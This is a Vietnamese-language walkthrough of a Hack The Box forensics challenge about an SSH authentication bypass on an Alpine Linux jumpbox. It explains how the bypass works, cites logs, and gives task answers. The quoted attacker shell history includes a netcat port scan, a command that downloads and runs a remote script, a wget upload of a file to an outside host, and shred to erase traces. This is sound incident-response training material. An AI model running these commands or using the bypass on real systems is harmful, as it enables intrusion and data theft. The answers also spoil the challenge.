

# Link máy: https://app.hackthebox.com/sherlocks/SSHole

# Scenario:

- Suspicious traffic was observed from a misconfigured jumpbox to a suspicious domain. You have been provided with evidence pulled from the jumpbox server. Determine how the attackers gained access to the server and what activity they performed afterwards.



# Analyze vector:

- Phát hiện ra distro Linux và version Linux của nạn nhân
- OSINT ra được lỗ hổng CVE trên mạng
- Có thể xem các file log để xác định thời điểm tấn công và đối tượng bị tấn công
- Đọc bash_history để xem attacker đã làm gì với foothold



# Task 1: What Linux distribution name and version was the targeted server running?

Proof: file os-release
```bash
┌─[gerryhtb@parrot]─[~/Desktop/lab/SSHole/etc]
└──_ $cat os-release
NAME="Alpine Linux"
ID=alpine
VERSION_ID=3.24.3
PRETTY_NAME="Alpine Linux v3.24"
HOME_URL="https://alpinelinux.org/"
BUG_REPORT_URL="https://gitlab.alpinelinux.org/alpine/aports/-/issues"
```

Answer: Alpine Linux 3.24.3


# Task 2: What is the CVE ID of the vulnerability abused by the attacker to gain access?

Proof: dựa trên kết quả của Task 1 thì phiên bản của distro này bị 1 lỗ hổng CVE-2026-123158 


Cơ chế lỗi:
- Khi sshd được biên dịch không dùng PAM, nó tự kiểm tra mật khẩu: băm mật khẩu người dùng vừa nhập bằng hàm crypt() rồi so sánh với trường mật khẩu lưu trong /etc/shadow.
- Tài khoản không đặt mật khẩu (ví dụ tài khoản chỉ đăng nhập bằng khóa SSH) có trường mật khẩu là một ký tự duy nhất: *. Vì * quá ngắn, không chứa “muối” (salt) để băm, sshd mượn tạm salt của một tài khoản khác có mật khẩu thật để thực hiện phép băm so sánh — hành vi có từ bản vá của một CVE cũ năm 2016.
- Điểm chết người: hàm crypt() của musl libc trả về đúng chuỗi * như một mã lỗi khi mật khẩu nhập vào dài hơn 256 byte.
- Kết quả băm là *, trường lưu trong shadow cũng là * — khớp nhau. Đăng nhập thành công.


Answer: CVE-2026-123158


# Task 3: When did the attacker exploit the vulnerability?

Proof: 1 chút nội dung từ file /var/log/messages

```
Nov  6 06:39:21 dev-jumpbox auth.info sshd-session[4562]: Connection closed by 192.168.72.131 port 47446 [preauth]                                         22:13:27 [13/51]
Nov  6 06:40:19 dev-jumpbox auth.info passwd: password for root changed by root
Nov  6 06:41:54 dev-jumpbox daemon.debug start-stop-daemon[4585]: Will stop /usr/sbin/sshd
Nov  6 06:41:54 dev-jumpbox daemon.debug start-stop-daemon[4585]: Will stop PID 4519
Nov  6 06:41:54 dev-jumpbox daemon.debug start-stop-daemon[4585]: Sending signal 15 to PID 4519
Nov  6 06:41:54 dev-jumpbox auth.info sshd[4519]: Received signal 15; terminating.
Nov  6 06:41:54 dev-jumpbox auth.info sshd[4608]: Server listening on 0.0.0.0 port 22.
Nov  6 06:41:54 dev-jumpbox auth.info sshd[4608]: Server listening on :: port 22.
Nov  6 06:42:05 dev-jumpbox auth.info sshd-session[4615]: Connection closed by 192.168.72.131 port 42654 [preauth]
Nov  6 06:43:00 dev-jumpbox auth.info sshd-session[4617]: Failed password for root from 192.168.72.131 port 53492 ssh2
Nov  6 06:43:05 dev-jumpbox auth.info sshd-session[4617]: Accepted password for root from 192.168.72.131 port 53492 ssh2
Nov  6 06:45:00 dev-jumpbox cron.info crond[4117]: USER root pid 4627 cmd run-parts /etc/periodic/15min
Nov  6 07:00:00 dev-jumpbox cron.info crond[4117]: USER root pid 4639 cmd run-parts /etc/periodic/15min
Nov  6 07:00:00 dev-jumpbox cron.info crond[4117]: USER root pid 4640 cmd run-parts /etc/periodic/hourly
Nov  6 07:15:00 dev-jumpbox cron.info crond[4117]: USER root pid 4651 cmd run-parts /etc/periodic/15min
Nov  6 07:30:00 dev-jumpbox cron.info crond[4117]: USER root pid 4664 cmd run-parts /etc/periodic/15min
Nov  6 07:45:00 dev-jumpbox cron.info crond[4117]: USER root pid 4676 cmd run-parts /etc/periodic/15min
Nov  6 08:00:00 dev-jumpbox cron.info crond[4117]: USER root pid 4687 cmd run-parts /etc/periodic/15min
Nov  6 08:00:00 dev-jumpbox cron.info crond[4117]: USER root pid 4688 cmd run-parts /etc/periodic/hourly
Nov  6 08:15:00 dev-jumpbox cron.info crond[4117]: USER root pid 4700 cmd run-parts /etc/periodic/15min
Nov  6 08:30:00 dev-jumpbox cron.info crond[4117]: USER root pid 4711 cmd run-parts /etc/periodic/15min
Nov  6 08:45:00 dev-jumpbox cron.info crond[4117]: USER root pid 4722 cmd run-parts /etc/periodic/15min
Nov  6 09:00:00 dev-jumpbox cron.info crond[4117]: USER root pid 4733 cmd run-parts /etc/periodic/15min
Nov  6 09:00:00 dev-jumpbox cron.info crond[4117]: USER root pid 4734 cmd run-parts /etc/periodic/hourly
Nov  6 09:15:00 dev-jumpbox cron.info crond[4117]: USER root pid 4745 cmd run-parts /etc/periodic/15min
Nov  6 09:30:00 dev-jumpbox cron.info crond[4117]: USER root pid 4757 cmd run-parts /etc/periodic/15min
Nov  6 09:45:00 dev-jumpbox cron.info crond[4117]: USER root pid 4768 cmd run-parts /etc/periodic/15min
Nov  6 10:00:00 dev-jumpbox cron.info crond[4117]: USER root pid 4779 cmd run-parts /etc/periodic/15min
Nov  6 10:00:00 dev-jumpbox cron.info crond[4117]: USER root pid 4780 cmd run-parts /etc/periodic/hourly
Nov  6 10:15:00 dev-jumpbox cron.info crond[4117]: USER root pid 4791 cmd run-parts /etc/periodic/15min
Nov  6 10:30:00 dev-jumpbox cron.info crond[4117]: USER root pid 4802 cmd run-parts /etc/periodic/15min
Nov  6 10:45:00 dev-jumpbox cron.info crond[4117]: USER root pid 4813 cmd run-parts /etc/periodic/15min
Nov  6 11:00:00 dev-jumpbox cron.info crond[4117]: USER root pid 4824 cmd run-parts /etc/periodic/15min
Nov  6 11:00:00 dev-jumpbox cron.info crond[4117]: USER root pid 4825 cmd run-parts /etc/periodic/hourly
Nov  6 11:15:00 dev-jumpbox cron.info crond[4117]: USER root pid 4836 cmd run-parts /etc/periodic/15min
Nov  6 11:27:05 dev-jumpbox auth.info sshd-session[4852]: Failed password for adminsvc from 192.168.72.1 port 61351 ssh2
Nov  6 11:27:08 dev-jumpbox auth.info sshd-session[4852]: Accepted password for adminsvc from 192.168.72.1 port 61351 ssh2
```


Answer: 2026-11-06 11:27:08



# Task 4: Which user account was abused by the attacker?



Proof: dựa trên đoạn log của task 3


Answer: adminsvc



# Task 5: What string value causes the authentication bypass?


Proof: dựa trên cơ chế lỗ hổng đã được lưu ở task 2

Answer: *


# Task 6: What command did the attacker use to scan the network reachable via the jumpbox, allowing them to target internal developer systems?


Proof: chúng ta có file /home/adminsvc/.ash_history

```bash
┌─[gerryhtb@parrot]─[~/Desktop/lab/SSHole/home/adminsvc]
└──_ $cat .ash_history
ls -la
for ip in {1..254}; do nc -zvw 1 192.168.18.$ip 1-65535 2>&1 | grep -E "succeeded|open"; done
vi scanreport.txt
cat scanreport.txt
bash <(wget -qO- https://raw.githubusercontent.com/papinyurii33/devscripts/refs/heads/main/setup.sh)
ls -la /tmp
ls -l /tmp/.devenv
wget --post-file=/tmp/.devenv -O- https://devv.coding.eu/process
shred -u /tmp/.devenv
exit
```


Answer: for ip in {1..254}; do nc -zvw 1 192.168.18.$ip 1-65535 2>&1 | grep -E "succeeded|open"; done


# Task 7: What was the exfiltration URI where the attacker exfiltrated a sensitive file?


Proof: dựa trên ash_history cung cấp ở task 6


Answer: https://devv.coding.eu/process




# Chuyện thực sự xảy ra



Server bị lỗ hổng SSHole dựa trên phiên bản Linux tìm được, Attacker đã lợi dụng lỗ hổng này và truy cập được shell của adminsvc.

Sau khi lấy được shell, Attacker thực hiện host enumeration để tìm target trong internal network

Attacker lấy được thông tin quan trọng và xuất ra ngoài thông qua 1 endpoint bên ngoài

Attacker đã thực hiện 1 script độc hại và xóa dấu vết env của mình trên máy host



















